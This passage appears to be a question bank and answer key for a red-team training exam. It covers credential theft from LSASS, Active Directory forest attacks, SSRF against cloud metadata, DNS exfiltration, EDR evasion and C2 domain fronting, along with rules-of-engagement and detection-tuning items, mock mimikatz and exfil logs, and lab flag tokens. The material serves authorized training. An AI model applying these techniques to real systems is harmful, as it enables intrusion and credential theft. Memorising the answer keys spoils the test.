            name: "mimikatz output (excerpt)",
            body:
              "mimikatz # privilege::debug\n" +
              "Privilege '20' OK\n" +
              "\n" +
              "mimikatz # token::elevate\n" +
              "Token Id  : 0\n" +
              "User     : NT AUTHORITY\\SYSTEM\n" +
              "\n" +
              "mimikatz # sekurlsa::logonpasswords\n" +
              "ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)\n" +
              " -> with 0 of 0\n" +
              "\n" +
              "# reg query HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa /v RunAsPPL\n" +
              "    RunAsPPL    REG_DWORD    0x1",
          },
        ],
        task: "What is the cause, and what is the correct next step?",
        format: "Pick one option.",
      },
      options: [
        "LSASS runs as a Protected Process Light (RunAsPPL=1) — even SYSTEM cannot open it with the required rights. Use a PPL bypass (PPLdump-style abuse of a vulnerable signed driver) or pivot to credential sources that never touch LSASS (DCSync, DPAPI, registry hives).",
        "You forgot to run mimikatz as administrator — relaunch elevated and retry.",
        "LSASS is out of memory and must be restarted before dumping.",
        "Use sekurlsa::ekeys instead — the ekeys module reads LSASS through a different API that PPL does not protect.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Error 5 (ERROR_ACCESS_DENIED) from acquireLSA with SYSTEM in hand, plus RunAsPPL=1 in the registry, is the textbook Protected Process Light signature — the protection is a process-protection level, so even NT AUTHORITY\\SYSTEM is below it. The bypasses abuse the PPL loading rules themselves (a legitimately signed but vulnerable driver/service runs at a protected level and opens LSASS for you), or you simply collect elsewhere: DCSync from the DC, DPAPI blobs, or SAM/registry material. The ekeys module uses the same LSASS access path and fails identically.",
      },
    },
    // ---- Q60 incident deconfliction pause ----
    {
      idx: 60,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Day 6, 22:40: the client's SOC declares a P1 incident on a business unit and pages the engagement owner: 'is this you?'. Your RoE says deconfliction happens only via the pre-agreed out-of-band channel with the engagement owner, and active automation is currently running. What do you do RIGHT NOW?",
      options: [
        "Pause noisy automation, preserve current state and logs, answer the deconfliction request through the out-of-band channel only — and resume solely per the owner's written direction.",
        "Answer the SOC directly in their incident channel with full details of your activity so they can triage faster.",
        "Ignore it — the affected business unit is out of your scope, so it cannot be your problem.",
        "Purge all infrastructure and footholds immediately to avoid blame.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Deconfliction exists precisely for this moment, and it runs out-of-band because in-band channels may be monitored or impersonated during an incident. The operator pauses anything that could collide with the response, documents state (which becomes evidence either way), and awaits direction — premature cleanup destroys both the engagement's value and the record of what was/wasn't you. Publicly claiming or denying activity in the client's incident channel is the engagement owner's call, not the operator's.",
      },
    },
    // ---- Q61 hypothesis-first detection ----
    {
      idx: 61,
      type: "mcq",
      domain: "Detection Engineering Under Fire",
      points: 10,
      prompt:
        "Your detection backlog has 400 candidate rules and engineering capacity for 30. Which sequencing reflects mature analytics development?",
      options: [
        "Hypothesis-first, threat-weighted: enumerate the techniques used by the actors that actually target this organization, verify a data source exists for each (coverage map), then build, tune and validate rules for the top gaps in order of asset exposure.",
        "Alphabetical by ATT&CK technique ID, so progress is easy to report to management.",
        "Import every vendor rule pack at once and disable what alerts too much over the following quarter.",
        "Wait for real incidents to reveal which detections are needed, then build those.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Detection is risk engineering: gap × adversary relevance × asset value. The coverage map comes first because a rule without a data source is a wish — and it routinely reveals that the cheapest wins are telemetry fixes, not rules. Bulk vendor packs import years of untested false positives, and incident-driven-only development means every lesson is paid for at retail price. Management progress reporting is what the coverage percentage is for.",
      },
    },
    // ---- Q62 SCENARIO: Sigma rule FP flood ----
    {
      idx: 62,
      type: "scenario",
      domain: "Detection Engineering Under Fire",
      points: 20,
      prompt: "HANDS-ON — Fix the noisy rule without losing the coverage.",
      scenario: {
        brief:
          "You are on the detection desk during the capstone with 40 minutes before the rule deploys to production. The SOC's newest Sigma rule shipped overnight and generated 48,000 alerts in one day — analysts are now ignoring the queue. Read the rule and pick the fix.",
        artifacts: [
          {
            name: "sigma rule (as deployed)",
            body:
              "title: Kerberoasting Possible\n" +
              "status: experimental\n" +
              "logsource:\n" +
              "  product: windows\n" +
              "  service: security\n" +
              "detection:\n" +
              "  selection:\n" +
              "    EventID: 4769\n" +
              "  condition: selection\n" +
              "level: high\n" +
              "\n" +
              "# alert stats (24h): 48,112 alerts\n" +
              "#   top subjects: 61% machine accounts ($-suffixed)\n" +
              "#   encryption types observed: 0x12 (AES256) 92%, 0x17 (RC4) 8%\n" +
              "#   top SPN: krbtgt/nordwind.test (krbtgt service tickets are normal KDC behavior)",
          },
        ],
        task: "Which change removes the false-positive flood while preserving Kerberoasting coverage?",
        format: "Pick one option.",
      },
      options: [
        "Raise the level from high to critical so the alerts get faster analyst attention.",
        "Constrain selection to TicketEncryption 0x17 (RC4-HMAC), exclude machine accounts (SubjectUserName ending in '$') and the krbtgt SPN, and add a threshold of distinct SPNs per requesting account — the signal lives in RC4 service tickets for user accounts, not in every TGS.",
        "Add a 7-day evaluation window to the rule so alerts batch weekly.",
        "Suppress alerts by source IP of the Domain Controller issuing the tickets.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The rule as written alerts on every TGS request in the domain — the KDC issues those constantly (machine accounts renew tickets, krbtgt service tickets are routine), hence 48k/day. Kerberoasting's signal is specific: RC4 (0x17) tickets requested by user (non-machine) accounts for service SPNs, ideally at enumeration volume. Suppression by DC IP would silence the only place TGS events come from, and raising severity or batching windows just changes how the noise is packaged.",
      },
    },
    // ---- Q63 threat-informed emulation ----
    {
      idx: 63,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "The client asks for a 'threat-informed' engagement next quarter. Which description is correct?",
      options: [
        "It means attacking the threat actor's own infrastructure in retaliation before they strike.",
        "It means downloading and detonating the actual malware the threat actor uses, inside the client's production network.",
        "It means randomizing your TTPs so thoroughly that no pattern matches any known actor.",
        "Threat-informed emulation adopts the observed TTPs of a specific threat-actor profile (from CTI) and executes exactly those techniques to test whether the environment resists that behavior pattern — emulating behavior, not binaries.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Emulation plans (in the MITRE CTID sense) translate an actor's CTI profile into a scripted set of techniques; the red team walks them and the blue team measures what fires, turning 'how would we do against THIS actor?' into a testable question. Running the actor's real malware is reckless and rarely in scope, total randomization is the opposite of emulation, and retaliation is flatly illegal — 'hacking back' remains a crime regardless of who started it.",
      },
    },
    // ---- Q64 unhooking residual risk ----
    {
      idx: 64,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "The classic ntdll unhooking technique maps a fresh ntdll.dll from disk (or a known-good section) and copies its .text over the loaded copy's. What residual detection risk remains after a successful copy?",
      options: [
        "Windows reloads ntdll from the loader every 15 minutes, so the hooks return automatically and the bypass expires.",
        "None — once ntdll is restored, the process is indistinguishable from a legitimate one to every sensor.",
        "Userland unhooking only defeats userland inline hooks: kernel callbacks and out-of-process ETW still observe every syscall the beacon makes, and the sensor can detect the .text modification itself by comparing the in-memory section against the on-disk image or watching the file read of ntdll from an unexpected process.",
        "The KnownDlls section is copy-on-write, so the overwrite silently fails and the hooks persist.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Unhooking is a userland-vs-userland move: it removes the trampolines the EDR's injected DLL installed, but the kernel-side sensors (callbacks on process/thread/memory operations) and ETW providers hosted in other processes never depended on those hooks. And the repair operation itself is noisy — a .text hash mismatch on ntdll or an ordinary process suddenly reading ntdll from disk is a well-known detection. ntdll is not periodically reloaded, and the section mapping works precisely because mappings can be made writable or the copy done via a duplicate section.",
      },
    },
    // ---- Q65 PRACTICAL: blind log source ----
    {
      idx: 65,
      type: "practical",
      domain: "Detection Engineering Under Fire",
      points: 30,
      prompt: "PRACTICAL LAB — find the blind log source under time pressure.",
      practical: {
        brief:
          "You are seconded to Nordwind's SOC during the capstone: an analyst suspects DNS exfiltration from WKSTN-22 last night, but SIEM queries for DNS return nothing — as if the telemetry never existed. The tuning workshop closes in an hour. Find the blind log source, locate the raw proof in the local archive, and recover the validation token the red team's exfil test embedded.",
        task:
          "Work the incident ticket, identify which log source never reaches the SIEM, find the raw DNS archive on this host, and recover the validation token recorded alongside it.",
        format: "rtd{snake_case_words}",
        env: {
          host: "soc-ops-02",
          user: "socops",
          os: "linux",
          motd: "SOC tuning workshop — IR window closes 17:00",
          files: {
            "/opt/soc/incident-4712.md":
              "INCIDENT 4712 (open, P2) — 2025-06-11\n" +
              "Analyst suspects DNS exfiltration from 10.20.8.22 (WKSTN-22) between 03:00-04:00.\n" +
              "SIEM queries for DNS events in that window return NOTHING — no source appears to exist.\n" +
              "Tasking: identify the blind log source, locate the raw resolver archive on this host, and recover the validation token recorded alongside the capture.",
            "/opt/soc/coverage_matrix.md":
              "detection coverage matrix (tuning workshop):\n" +
              "technique             detection              data source        status\n" +
              "Kerberoasting         sigma 4769 RC4         winlogbeat sec     OK\n" +
              "LSASS access          sysmon EID 10          sysmon             OK\n" +
              "PowerShell obfusc.    AMSI content log       amsi agent         OK\n" +
              "DNS tunneling         -                      -                  GAP\n" +
              "Log clears            1102 correlation      winlogbeat sec     OK",
            "/opt/soc/detections/kerberoast_rc4.yml":
              "title: Kerberoasting - RC4 TGS Request\n" +
              "detection:\n" +
              "  selection:\n" +
              "    EventID: 4769\n" +
              "    TicketEncryption: '0x17'\n" +
              "  filter:\n" +
              "    SubjectUserName|endswith: '$'\n" +
              "  condition: selection and not filter\n" +
              "level: high",
            "/etc/filebeat/filebeat.yml":
              "filebeat.inputs:\n" +
              "- type: winlogbeat\n" +
              "  event_id: 4624,4625,4768,4769,1102\n" +
              "- type: syslog\n" +
              "  paths: /var/log/soc/*.log\n" +
              "# NOTE: the packetbeat dns module was never deployed on 10.20.8.0/24 — no DNS telemetry reaches the SIEM from that segment\n" +
              "# raw resolver logs exist locally per resolver: /opt/soc/archive/dns/",
            "/opt/soc/archive/dns/dns-2025-06-11.log":
              "03:07:12 10.20.8.22 A    cdn.nordwind.test. IN A 10.20.4.30\n" +
              "03:09:44 10.20.8.22 A    wsus.nordwind.test. IN A 10.20.4.51\n" +
              "03:12:41 10.20.8.22 TXT  mfzg63dfmr2hgylnorsxxi5daxi.exfil-lane.nordwind-c2.test.\n" +
              "03:12:44 10.20.8.22 TXT  gaudemfzg63dfmr2hgylnorsxxi5daxi.exfil-lane.nordwind-c2.test.\n" +
              "03:12:47 10.20.8.22 TXT  nzsxei2doyb44vq3mfzg63dfmr2hgyln.exfil-lane.nordwind-c2.test.\n" +
              "03:21:09 10.20.8.22 A    wpad.nordwind.test. IN A 10.20.4.2",
            "/opt/soc/archive/dns/validation-note.txt":
              "validation run 2025-06-11 03:12 — red team exfil test over TXT labels\n" +
              "gap report token: rtd{dns_blind_source_unshipped}\n" +
              "note: this segment's DNS never reaches the SIEM (module never deployed) — raw logs are resolver-local only",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{dns_blind_source_unshipped}"],
        explain:
          "The ticket says DNS returns nothing; the coverage matrix names the gap (DNS tunneling — no source); filebeat.yml explains why (packetbeat DNS module never deployed on that segment, raw logs stay resolver-local). Following the pointer into /opt/soc/archive/dns/ exposes the TXT-label exfil burst at 03:12 and the validation note carrying the gap-report token. The workshop's remediation writes itself: deploy the DNS module/forward the resolver logs, then write the tunneling detection (long-label entropy, TXT volume, unique-subdomain rates).",
      },
    },
    // ---- Q66 PrinterBug + unconstrained delegation ----
    {
      idx: 66,
      type: "mcq",
      domain: "AD Forest Compromise",
      points: 10,
      prompt:
        "Nordwind still runs APP-01 with UNCONSTRAINED delegation. You have low-priv domain credentials and network position. How does the MS-RPRN 'PrinterBug' combine with that configuration?",
      options: [
        "The spooler bug coerces a machine account (typically the DC's) to authenticate to a host you control — when the authenticating account is a service running on your unconstrained-delegation host, its TGT is cached in that host's LSASS, and you harvest a DC TGT you can replay for DCSync.",
        "The PrinterBug directly loads an attacker DLL into the spooler and executes as SYSTEM, giving a domain-admin shell.",
        "It disables SMB signing on APP-01, enabling NTLM relay to the domain controller.",
        "It dumps the print spooler's cached credentials for every user who ever printed to APP-01.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Unconstrained delegation means 'when anyone authenticates TO this host, leave your TGT here' — the PrinterBug (RpcRemoteFindFirstPrinterChangeNotification) is just the coercion primitive that makes a high-value account (the DC machine account, whose spooler also runs) authenticate to you. Once DC$'s TGT sits in your host's LSASS, you can present it for LDAP replication — DCSync as the DC. This is exactly why the combo killed unconstrained delegation as an architecture, and why 'disable the spooler' appears in both remediation stories.",
      },
    },
    // ---- Q67 pause triggers ----
    {
      idx: 67,
      type: "multi",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Which THREE situations are legitimate triggers for pausing operations mid-engagement (per a standard RoE)?",
      options: [
        "Possible overlap with a real client-side incident on production systems — until deconfliction confirms it is not an intrusion.",
        "After each captured flag, to keep the running report tidy.",
        "Unintended degradation of an in-scope service, even if it self-recovers minutes later.",
        "Discovery that an asset's ownership or scope classification is ambiguous (possibly out of scope).",
        "Whenever your egress NAT rotates its source port, since attribution is temporarily unclear.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Pause triggers are about safety and authorization boundaries: incident overlap (your actions may corrupt a real investigation), collateral impact (availability is almost always protected), and scope ambiguity (touching an unowned asset is how engagements get terminated). Flag-count cadence and NAT port rotation are operational trivia with no safety or authorization dimension — though any pause should follow the RoE's notification procedure so the client can distinguish 'paused' from 'detected'.",
      },
    },
    // ---- Q68 make vs steal token ----
    {
      idx: 68,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "You have a user's plaintext credentials and also a running process owned by that same user on the target. When is stealing (duplicating) the token from the process preferable to making a token with the credentials?",
      options: [
        "When OPSEC demands no new logon events: duplicating an existing token reuses a live logon session (no fresh 4624/4625 trail anywhere), whereas making a token creates a new logon session via LogonUser that the DC or host records.",
        "When the target machine lacks the SeAssignPrimaryTokenPrivilege needed for LogonUser.",
        "Stolen tokens never expire, so it is preferable in every situation.",
        "Stolen tokens carry the SYSTEM integrity level, making them strictly more privileged than made tokens.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "A made token = a new logon session, which is a detectable event (and a failed make is a 4625 gift to the blue team); a stolen/duplicated token rides an existing session and generates no new logon telemetry. The trade: a stolen token inherits its session's restrictions (logon type, group membership at capture time, expiry with the session), so it is neither immortal nor inherently elevated. Privilege requirements differ per logon type, but SYSTEM-level token theft typically needs SeDebugPrivilege, not SeAssignPrimaryTokenPrivilege.",
      },
    },
    // ---- Q69 SCENARIO: forest trust SID history ----
    {
      idx: 69,
      type: "scenario",
      domain: "AD Forest Compromise",
      points: 20,
      prompt: "HANDS-ON — Read the trust enumeration and identify the cross-forest attack.",
      scenario: {
        brief:
          "Nordwind acquired a partner company; the two forests are now connected. From your domain-admin position in nordwind.test you enumerate the trust. Determine which attack the misconfiguration enables against the partner forest.",
        artifacts: [
          {
            name: "trust enumeration (PowerView-style)",
            body:
              "Source              : nordwind.test\n" +
              "Target              : partner.example\n" +
              "TrustType           : ForestTransitive\n" +
              "SIDFilteringQuarantine : False   (SID filtering NOT enforced)\n" +
              "SelectiveAuthentication : False\n" +
              "\n" +
              "partner.example (from recon):\n" +
              "  Enterprise Admins SID : S-1-5-21-9988776655-4433221100-5566778899-519\n" +
              "  domain functional level: 2016",
          },
        ],
        task: "Which attack does the trust misconfiguration enable?",
        format: "Pick one option.",
      },
      options: [
        "Forge a golden ticket in nordwind.test carrying sIDHistory populated with partner.example's Enterprise Admins SID — with SID filtering disabled, the partner forest honors the foreign SID and grants forest-root-level access.",
        "Kerberoast partner.example's krbtgt account directly through the trust and replay its hash locally.",
        "Reset the partner forest's domain controller machine passwords through the transitive trust path.",
        "Nothing — forest trusts are always safe because Kerberos encrypts tickets end-to-end.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "SID filtering exists precisely to strip SIDs from other domains out of authentication material crossing a trust — quarantine disabled means it doesn't. A golden ticket forged with your (already compromised) nordwind KRBTGT key, plus an sIDHistory entry holding the partner's EA SID (ending -519), is accepted across the trust at face value: the partner sees a foreign user that belongs to its own Enterprise Admins group. This is the classic cross-trust escalation, and the reason 'SIDFilteringQuarantine: False' on a forest trust is a critical finding, not a curiosity.",
      },
    },
    // ---- Q70 GCP metadata ----
    {
      idx: 70,
      type: "mcq",
      domain: "Cloud Attack Paths",
      points: 10,
      prompt:
        "You find SSRF in an app hosted on a GCE VM. To read the instance's service-account token from the metadata server, what is required?",
      options: [
        "First PUT a session token to the metadata endpoint exactly as in AWS IMDSv2, then GET the credentials path.",
        "Send the header `Metadata-Flavor: Google` and GET /computeMetadata/v1/instance/service-accounts/default/token — requests without that header are refused; you receive a short-lived OAuth access token whose scopes match the service account.",
        "Root on the VM — the metadata endpoint only answers localhost with a signed TLS client cert.",
        "The token is only available from the serial console output of the instance.",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "GCP's defense-in-depth for the metadata server is header-based (Metadata-Flavor: Google, or the older X-Google-Metadata-Headers) so naive SSRF libraries and curl-redirect chains fail without it — but any attacker who controls headers reads the service-account token, which is a short-lived OAuth token limited by the SA's scopes. There is no PUT/token dance (that's AWS IMDSv2), and scoping the SA tightly is the actual mitigation, since the SSRF will always be able to speak to 169.254.169.254 from the host.",
      },
    },
    // ---- Q71 scope boundary discipline ----
    {
      idx: 71,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Exploiting an in-scope application host yields working domain credentials that would compromise a domain controller at 10.20.1.10 — a subnet explicitly excluded by the signed RoE (only 10.20.5.0/24 is authorized). The client's SOC lead is enthusiastic and says 'go for it, we want to see the full chain'. What is the correct sequence?",
      options: [
        "Stop at the boundary, document the finding and its potential blast radius ('forest compromise is one login away'), and request a written amendment from the engagement owner before touching the DC — the SOC lead's verbal enthusiasm is not authorization.",
        "A quick read-only LDAP bind to 'confirm impact' first, then document — verification is not exploitation.",
        "Full compromise — you already hold the credentials, so using them is implicitly authorized.",
        "Omit the finding from the report since the DC is out of scope and out of reach.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The finding (credentials recoverable from an in-scope host) is fully reportable in-scope intelligence; using them against an excluded target is where authorization ends — and even a 'read-only' bind IS the attack (authentication to an out-of-scope system). Verbal approval from an enthusiastic technical stakeholder cannot amend a signed legal document; only the engagement owner's written amendment can. This exact scenario is how engagements get terminated and operators get fired — the report should quantify the blast radius instead.",
      },
    },
    // ---- Q72 DNS exfil tradeoff ----
    {
      idx: 72,
      type: "mcq",
      domain: "Post-Ex & Collection",
      points: 10,
      prompt:
        "You must exfiltrate 40 MB of collected data from a network where direct egress is locked down but the recursive resolver reaches the internet. Which assessment of DNS exfiltration is correct?",
      options: [
        "Chunk and Base32-encode the data into subdomain labels under an NS-delegated zone you control — it blends with ordinary resolution but is slow (label-length limits), and it is highly visible to anyone trending long-label counts, unique-subdomain rates or NXDOMAIN ratios.",
        "DNS is blocked at practically every enterprise resolver, so the channel never works in practice.",
        "DNS exfiltration moves data inside MX records, which carry arbitrary-length bodies in a single query.",
        "Zone-transfer the data to the client's own domain controller, which always allows AXFR internally.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The channel works because resolvers almost always egress, and data rides query names (TXT answers are used for the return channel). The trade: each label caps around 63 bytes and each query carries a few hundred bytes, so 40 MB is hundreds of thousands of queries — a dramatic statistical fingerprint in unique-subdomain volume, label length and entropy. Mature defenders catch it with exactly those ratios; the operator's mitigation is patience (weeks of slow drip) or picking a richer channel.",
      },
    },
    // ---- Q73 executive summary structure ----
    {
      idx: 73,
      type: "mcq",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "The board will read exactly two pages of your 90-page report. Which executive-summary structure best serves them?",
      options: [
        "The full raw evidence with captions, proving every claim inline.",
        "A chronological diary of every operator action, so the board can follow the intrusion hour by hour.",
        "Risk-first narrative: an overall posture verdict, the 2-3 risk themes with business consequences and quantified blast radius, and a prioritized remediation roadmap with owners and rough effort — all technical detail deferred to the body and appendices.",
        "A tool-by-tool recap of scanner and C2 output, demonstrating coverage breadth.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Executives buy decisions, not techniques: the summary's job is to convert the engagement into 2-3 risk themes ('identity is the perimeter and it failed'), each with what an attacker could do to revenue/data/uptime and what fixing it costs. Chronology, evidence and tooling belong in the body where engineers and auditors will use them — the most common report failure is an executive summary that is really a shrunken technical chapter nobody can act on.",
      },
    },
    // ---- Q74 BYOVD ----
    {
      idx: 74,
      type: "mcq",
      domain: "Evasion Under EDR",
      points: 10,
      prompt:
        "BYOVD ('bring your own vulnerable driver') has become a staple EDR-evasion technique. On what does it rely?",
      options: [
        "Loading an abused but legitimately signed driver (e.g., one with a known physical-memory-read/write flaw such as CVE-2021-21551 in Dell's dbutil) to gain kernel execution, then removing EDR process handles/callbacks — code-signing enforcement passes because the driver is genuinely validly signed.",
        "Compiling a custom kernel driver and disabling PatchGuard so it loads anyway.",
        "Injecting the EDR's own DLL into your process to confuse its callback registration.",
        "Loading drivers exclusively in user mode via a compatibility shim.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Driver-signing enforcement (DSE) checks signatures, not intentions: a vendor-signed driver with a memory-access vulnerability is loaded without complaint, and the vulnerability hands you kernel read/write — enough to strip the EDR's ObRegisterCallbacks handles or kill its protected processes. Defenses are Microsoft's vulnerable-driver blocklist, HVCI/memory integrity, and vendor blocklist maintenance. Custom unsigned drivers are exactly what DSE stops, and PatchGuard protects kernel structures, not the loading path.",
      },
    },
    // ---- Q75 PRACTICAL: exfil staging discipline ----
    {
      idx: 75,
      type: "practical",
      domain: "Engagement Command",
      points: 30,
      prompt: "PRACTICAL LAB — run the exfil window with engagement discipline.",
      practical: {
        brief:
          "You are the night lead on the capstone's collection lane. Three lots are staged on the collection host, the exfil window W-3 opens tonight, and blue team activity means one source host is paused. Apply the RoE: only a fully-staged lot with a verified checksum may move in the window, and its authorization token must be recorded in the exfil log.",
        task:
          "Read the engagement RoE and handoff notes, pivot to the collection host, identify the READY lot, and recover its exfil authorization token.",
        format: "rtd{snake_case_words}",
        env: {
          host: "engage-comm-01",
          user: "oplead",
          os: "linux",
          motd: "engagement command post — Nordwind capstone, day 6",
          files: {
            "/opt/engage/ROE-excerpt.md":
              "NORDWIND CAPSTONE — RULES OF ENGAGEMENT (excerpt)\n" +
              "Data handling:\n" +
              "- collected data is staged in lots on the collection host (collect-01.internal, ssh collector@collect-01.internal)\n" +
              "- exfiltration is authorized ONLY for fully-staged lots during an open window; current approved window: W-3 (21:00-23:00 UTC)\n" +
              "- each ready lot carries its exfil authorization token; the night lead records it in the exfil log before transfer\n" +
              "Operational pause:\n" +
              "- blue team observed anomalous SMB tonight — stay off FILESRV-01 until further notice",
            "/opt/engage/comms.log":
              "[19:02] client engagement owner: window W-3 confirmed for tonight\n" +
              "[19:40] infra: all lanes green except FILESRV-01 (pause per RoE)\n" +
              "[20:15] day lead: handing over to night lead — see /home/oplead/handoff.md",
            "/home/oplead/handoff.md":
              "Night handoff:\n" +
              "- three lots are staged on collect-01.internal; only the READY one (all chunks present + checksum OK) may move in W-3\n" +
              "- its token file authorizes the exfil — capture it for the exfil log\n" +
              "- lots that are incomplete or failed checksum stay put, no exceptions",
            "/opt/engage/asset-inventory.md":
              "in-scope asset status (day 6):\n" +
              "  WKSTN-22    active lane — collection staged (lot-2)\n" +
              "  APP-01      active lane — collection staged (lot-3)\n" +
              "  FILESRV-01  PAUSED per RoE (anomalous SMB observed by blue team)",
            "/opt/engage/window-schedule.md":
              "approved exfil windows (UTC):\n" +
              "  W-1  2025-06-09 21:00-23:00  closed\n" +
              "  W-2  2025-06-10 21:00-23:00  closed\n" +
              "  W-3  2025-06-11 21:00-23:00  OPEN (confirmed by engagement owner 19:02)",
          },
          systems: [
            {
              host: "collect-01.internal",
              user: "collector",
              os: "linux",
              motd: "collection host — staged lots (simulated)",
              files: {
                "/srv/stage/README":
                  "staging lots (immutable once sealed):\n" +
                  "lot-1, lot-2, lot-3 — manifest.txt inside each describes state",
                "/srv/stage/lot-1/manifest.txt":
                  "lot-1: collection from FILESRV-01\n" +
                  "chunks: 2/3 (chunk-3 pending — source host paused per RoE)\n" +
                  "checksum: n/a\n" +
                  "status: INCOMPLETE",
                "/srv/stage/lot-2/manifest.txt":
                  "lot-2: collection from WKSTN-22\n" +
                  "chunks: 3/3\n" +
                  "checksum: FAILED (chunk-2 bit rot detected)\n" +
                  "status: DO NOT EXFIL",
                "/srv/stage/lot-3/manifest.txt":
                  "lot-3: collection from APP-01\n" +
                  "chunks: 3/3\n" +
                  "checksum: OK\n" +
                  "status: READY — exfil window W-3; token in exfil_token.txt",
                "/srv/stage/lot-3/exfil_token.txt":
                  "W-3 exfil authorization (lot-3)\n" +
                  "token: rtd{staging_lot_exfil_window}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{staging_lot_exfil_window}"],
        explain:
          "The RoE and handoff define the decision: a lot may move only if it is fully chunked AND checksum-verified, inside the W-3 window. lot-1 is incomplete (its source host is paused under the same RoE), lot-2 failed its checksum, so lot-3 is the only legal transfer — and its authorization token is the artifact the night lead must log. Exfiltration discipline is engagement command work: the data is worthless if the process that moved it was unauthorized.",
      },
    },
    // ---- Q76 out-of-band deconfliction ----
    {
      idx: 76,
      type: "mcq",
      domain: "Engagement Command",
      points: 10,
      prompt:
        "Why does a mature RoE require the deconfliction channel to run out-of-band (dedicated phone/Signal) instead of the client's email or Slack?",
      options: [
        "It is purely a billing concern — out-of-band calls are cheaper than licensed chat seats.",
        "Out-of-band channels are faster to subpoena after the engagement.",
        "Email attachments cannot hold encrypted reports, so a phone channel is the only compliant delivery.",
        "In-band channels live inside the monitored environment — blue may be hunting 'attacker comms', the channel can be impersonated mid-incident, and out-of-band contact with pre-agreed authentication words proves who is who exactly when it matters most.",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Deconfliction happens at the worst possible moment — an active incident — when trust in every in-band channel collapses: the SOC may be watching it, an intruder may be reading it, and nobody can verify identity. A pre-agreed out-of-band line with authentication words (or keys) is the only channel both parties can trust during the crisis. The rest are bureaucratic caricatures of the actual operational reason.",
      },
    },
    // ---- Q77 exec summary practices ----
    {
      idx: 77,
      type: "multi",
      domain: "Reporting & Debrief",
      points: 10,
      prompt:
        "Which THREE practices make a technical finding land with non-technical leadership?",
      options: [
        "Lead with business impact — what an attacker could do to revenue, data, or uptime — then supply the technical detail as support.",
        "Include the full raw scanner output in the executive summary so nothing is hidden.",
        "Quantify blast radius in concrete units: records reachable, accounts taken, hours of downtime.",
        "Assign every finding the same severity so no stakeholder feels neglected.",
        "Tie each risk theme to a prioritized remediation with an owner and rough effort.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "Executives buy risk, not techniques: 'a pre-auth bug allows full customer-record export' is a decision (patch now, budget X), while 'reflected XSS in /search' is trivia. Concrete blast radius (1.2M records, 400 accounts, 6h downtime) turns severity into business math, and a prioritized roadmap converts anxiety into assignments. Raw dumps in the exec summary destroy credibility, and flat severity scales guarantee the board mis-allocates money.",
      },
    },
    // ---- Q78 domain aging ----
    {
      idx: 78,
      type: "mcq",
      domain: "Infrastructure & C2",
      points: 10,
      prompt:
        "Your infrastructure lead registers the C2 domains for next quarter's engagement NOW, twelve months early, and parks benign content on them. What is the operational rationale?",
      options: [
        "Domain age increases the available TLS cipher strength on the CDN.",
        "Registrars legally require a 90-day cooling period before a domain may serve TLS.",
        "Reputation systems and analyst triage weight domain age: a fresh registration with Let's Encrypt certs and immediate beaconing is a textbook indicator, while an aged domain with plausible history survives security-gate and analyst scrutiny far longer.",
        "Aged domains receive free CDN quota and DDoS protection by default.",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Domain age is one of the cheapest reputation signals defenders have — newly-registered-domain feeds and passive-DNS age checks feed straight into NDR and email gates. Pre-registering, warming with plausible content (a blog, a status page), and only then routing covert traffic makes the asset indistinguishable from a boring small business. The registration and cert mechanics themselves take minutes; the aging cannot be rushed, which is exactly why it is planned a year out.",
      },
    },
    // ---- Q79 SCENARIO: identify the C2 blending ----
    {
      idx: 79,
      type: "scenario",
      domain: "Infrastructure & C2",
      points: 20,
      prompt: "HANDS-ON — Identify the egress blending technique from the traffic artifacts.",
      scenario: {
        brief:
          "You are the analyst assigned to the engagement's infrastructure debrief. The client's SSL-inspecting proxy retained a session from WKSTN-22 during the C2 window. Determine which blending technique the operator used.",
        artifacts: [
          {
            name: "proxy session record",
            body:
              "2025-06-11T02:14:07Z  WKSTN-22 (10.20.8.22)\n" +
              "TLS SNI:              cdn-assets.vendor-cdn.test     (vendor CDN, allow-listed category: software updates)\n" +
              "Certificate subject:  *.vendor-cdn.test              (valid, trusted, matches SNI)\n" +
              "HTTP/1.1 Host header: ops-stage-03.nordwind-cdn.test (different origin, same CDN)\n" +
              "Request:              GET /api/v1/telemetry/batch?sid=8f3a...  (2.8 KB, ~60s cadence, jitter visible)\n" +
              "Response:             200 OK, content-type application/json, 1.1 KB\n" +
              "CDN routing note:     request routed to origin nordwind-cdn.test per Host header, not SNI",
          },
        ],
        task: "Which technique do the artifacts demonstrate?",
        format: "Pick one option.",
      },
      options: [
        "Domain fronting: the TLS SNI names an allow-listed front domain on a shared CDN while the inner Host header routes to the operator's origin on the same CDN.",
        "DNS tunneling over TXT records, with the SNI acting as a decoy.",
        "IPv6 covert channel with dual-stack preference inversion.",
